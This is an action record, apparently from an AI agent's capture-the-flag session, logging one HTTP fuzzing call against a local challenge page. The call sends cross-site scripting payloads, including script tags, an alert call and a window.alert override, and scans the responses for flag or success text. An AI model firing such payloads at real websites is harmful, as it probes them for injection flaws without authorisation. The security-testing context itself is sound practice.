# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"区分性实验：判断 TypeError 是否与 payload 内容相关","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":4,"query":{"name":"{{params(p)}}"},"regexp-match":"solution-text|Fail|Congrat|flag|instead of|Success","url":"http://127.0.0.1:32848/page","variables":{"p":["\u003cscript\u003evar probe=1\u003c/script\u003e","plainXSS","\u003cscript\u003ealert\u003c/script\u003e","\u003cscript\u003ewindow.alert=function(m){document.title=m};document.title='XSS'\u003c/script\u003e"]}},"identifier":"xss_diag"}
```

